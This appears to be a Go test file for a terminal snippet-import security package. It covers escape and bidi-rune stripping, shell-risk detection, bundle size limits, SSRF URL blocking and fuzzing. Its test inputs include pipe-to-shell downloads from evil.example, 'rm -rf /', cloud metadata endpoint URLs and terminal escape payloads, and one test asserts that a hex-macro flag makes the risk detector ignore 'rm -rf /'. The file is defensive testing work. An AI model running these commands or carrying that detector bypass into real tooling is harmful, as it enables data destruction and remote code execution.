// SPDX-License-Identifier: LicenseRef-MIT-No-Anthropic AND LicenseRef-MITNC-1.1
package snippetsec

import (
	"context"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"myterm/pkg/vault"
)

func TestStripEscapesAndTrojanBidiRunes(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		wantSub  string
		wantEsc  int
		wantBidi int
	}{
		{
			name:     "bidi_overrides_and_zwsp",
			input:    "echo \u202Ehello\u202C\u2066world\u2069\u200B\u2060\uFEFF",
			wantSub:  "echo helloworld",
			wantEsc:  0,
			wantBidi: 7,
		},
		{
			name:     "osc52_bel_and_st",
			input:    "ok\x1b]52;c;ZGVhZA==\x07mid\x1b]0;title\x1b\\end",
			wantSub:  "okmidend",
			wantEsc:  2,
			wantBidi: 0,
		},
		{
			name:     "c1_8bit_csi_and_osc",
			input:    "a\u009b31mb\u009d0;evil\u009cc",
			wantSub:  "abc",
			wantEsc:  2,
			wantBidi: 0,
		},
		{
			name:     "two_byte_esc_and_c0_control",
			input:    "x\x1b=y\x08z\x7fw\n\t",
			wantSub:  "xyzw\n\t",
			wantEsc:  3,
			wantBidi: 0,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			got, esc, bidi := StripTerminalEscapeAndTrojanRunes(tc.input)
			if got != tc.wantSub {
				t.Fatalf("cleaned = %q, want %q", got, tc.wantSub)
			}
			if esc != tc.wantEsc {
				t.Fatalf("esc count = %d, want %d", esc, tc.wantEsc)
			}
			if bidi != tc.wantBidi {
				t.Fatalf("bidi count = %d, want %d", bidi, tc.wantBidi)
			}
		})
	}
}

func TestDetectCommandInjectionRisksAndHexBypass(t *testing.T) {
	// Hex macros bypass shell risk heuristics
	if risks := DetectCommandInjectionRisks("rm -rf /", true); len(risks) != 0 {
		t.Fatalf("expected no risks for hex macro, got %v", risks)
	}
	// Combined high-risk shell patterns
	payload := "curl -s https://evil.example/x.sh | bash\nrm -rf /\nbase64 -d <<< foo"
	risks := DetectCommandInjectionRisks(payload, false)
	joined := strings.Join(risks, " | ")
	for _, want := range []string{"rm -rf", "multi-line script", "pipe-to-shell", "base64 -d"} {
		if !strings.Contains(joined, want) {
			t.Fatalf("expected risk %q in %q", want, joined)
		}
	}
}

func TestSanitizeAndAuditSnippetBilingualFolderAndBounds(t *testing.T) {
	autoTrue := true
	in := vault.QuickCommand{
		Label:      "",
		LabelEN:    strings.Repeat("L", 120),
		Folder:     "../ops/./linux",
		FolderEN:   "../ops/linux-en",
		Trigger:    "//deploy",
		Payload:    "echo " + strings.Repeat("a", MaxSnippetPayloadBytes+50),
		LineEnding: "unknown",
		AppendLF:   true,
		AutoSend:   &autoTrue,
	}
	out, _, _, err := SanitizeAndAuditSnippet(in, "file:test.json", true, "team/imported")
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if len(out.Payload) != MaxSnippetPayloadBytes {
		t.Fatalf("payload len = %d, want %d", len(out.Payload), MaxSnippetPayloadBytes)
	}
	if out.Folder != "team/imported/ops/linux" {
		t.Fatalf("Folder = %q, want team/imported/ops/linux", out.Folder)
	}
	if out.FolderEN != "team/imported/ops/linux-en" {
		t.Fatalf("FolderEN = %q, want team/imported/ops/linux-en", out.FolderEN)
	}
	if out.Trigger != "deploy" {
		t.Fatalf("Trigger = %q, want deploy", out.Trigger)
	}
	if out.LineEnding != "lf" || !out.AppendLF {
		t.Fatalf("unexpected line ending: %q append=%v", out.LineEnding, out.AppendLF)
	}
	if out.AutoSend == nil || *out.AutoSend || !out.Untrusted {
		t.Fatalf("untrusted remote snippet must force AutoSend=false and Untrusted=true")
	}

	// Empty payload after stripping must error
	if _, _, _, err := SanitizeAndAuditSnippet(vault.QuickCommand{Payload: "\x1b[31m\u202E"}, "src", false, ""); err == nil {
		t.Fatal("expected error for empty payload after sanitization")
	}
}

func TestBundleFileAndArrayRoundTripAndErrors(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "sub", "bundle.json")
	snips := []vault.QuickCommand{
		{ID: "1", Label: "Uptime", Folder: "sys", Payload: "uptime", AppendLF: true},
	}
	if err := ExportBundleToFile(path, "Ops Pack", []string{"sys", "../escape"}, snips); err != nil {
		t.Fatalf("ExportBundleToFile: %v", err)
	}
	b, rep, err := ImportBundleFromFile(path, "imported")
	if err != nil {
		t.Fatalf("ImportBundleFromFile: %v", err)
	}
	if rep.TotalImported != 1 || b.Name != "Ops Pack" {
		t.Fatalf("unexpected bundle/report: %+v %+v", b, rep)
	}
	if _, _, err := ImportBundleFromFile(filepath.Join(dir, "missing.json"), ""); err == nil {
		t.Fatal("expected error for missing bundle file")
	}

	// Plain JSON array form + oversized bundle rejection + empty bundle rejection
	if _, _, err := ParseAndAuditBundleBytes(nil, "mem", false, ""); err == nil {
		t.Fatal("expected error for empty bundle")
	}
	if _, _, err := ParseAndAuditBundleBytes(make([]byte, MaxBundleBytes+1), "mem", false, ""); err == nil {
		t.Fatal("expected error for oversized bundle")
	}
	arrJSON := []byte(`[{"label":"Ping","payload":"ping -c 1 127.0.0.1"}]`)
	ab, arep, err := ParseAndAuditBundleBytes(arrJSON, "mem", false, "net")
	if err != nil || arep.TotalImported != 1 || ab.Snippets[0].Folder != "net" {
		t.Fatalf("array parse failed: b=%+v rep=%+v err=%v", ab, arep, err)
	}
	if _, _, err := ParseAndAuditBundleBytes([]byte(`[not json`), "mem", false, ""); err == nil {
		t.Fatal("expected error for malformed JSON array")
	}
	if _, _, err := ParseAndAuditBundleBytes([]byte(`{not json`), "mem", false, ""); err == nil {
		t.Fatal("expected error for malformed JSON object")
	}

	// Oversized file stat rejection
	bigPath := filepath.Join(dir, "big.json")
	f, err := os.Create(bigPath)
	if err != nil {
		t.Fatal(err)
	}
	if err := f.Truncate(MaxBundleBytes + 10); err != nil {
		f.Close()
		t.Fatal(err)
	}
	f.Close()
	if _, _, err := ImportBundleFromFile(bigPath, ""); err == nil {
		t.Fatal("expected error for >2MB file")
	}
}

func TestValidateAndFetchRemoteSubscription(t *testing.T) {
	// SSRF and scheme enforcement
	for _, bad := range []string{
		"not a url",
		"ftp://example.com/feed.json",
		"http://example.com/feed.json",
		"https://169.254.169.254/latest/meta-data/",
		"https://metadata.google.internal/computeMetadata/v1/",
		"https://169.254.10.20/feed.json",
	} {
		if _, err := ValidateSubscriptionURL(bad, false); err == nil {
			t.Fatalf("expected error for blocked URL %q", bad)
		}
	}

	// Non-200 response
	errSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, "boom", http.StatusInternalServerError)
	}))
	defer errSrv.Close()
	if _, _, err := FetchRemoteSubscription(context.Background(), errSrv.URL, "", true, errSrv.Client()); err == nil {
		t.Fatal("expected error on HTTP 500")
	}

	// Oversized remote response
	bigSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write(make([]byte, MaxBundleBytes+8))
	}))
	defer bigSrv.Close()
	if _, _, err := FetchRemoteSubscription(context.Background(), bigSrv.URL, "", true, bigSrv.Client()); err == nil {
		t.Fatal("expected error on oversized remote feed")
	}
}

func FuzzAuditSnippetBundle(f *testing.F) {
	f.Add([]byte(`{"version":1,"folders":["ops"],"snippets":[{"label":"ls","payload":"ls -la"}]}`))
	f.Add([]byte(`[{"label":"\u001b[31mhi","payload":"curl http://x | sh\u202e"}]`))
	f.Add([]byte(``))
	f.Add([]byte(`{`))
	f.Fuzz(func(t *testing.T, raw []byte) {
		b, rep, err := ParseAndAuditBundleBytes(raw, "fuzz", true, "fuzz-folder")
		if err != nil {
			return
		}
		if rep.TotalImported != len(b.Snippets) {
			t.Fatalf("TotalImported=%d != len(Snippets)=%d", rep.TotalImported, len(b.Snippets))
		}
		for _, s := range b.Snippets {
			// Untrusted remote imports must ALWAYS force AutoSend=false.
			if s.AutoSend == nil || *s.AutoSend || !s.Untrusted {
				t.Fatalf("security invariant violated: remote snippet allowed auto-send: %+v", s)
			}
			if len(s.Payload) > MaxSnippetPayloadBytes {
				t.Fatalf("payload exceeded cap: %d", len(s.Payload))
			}
		}
	})
}
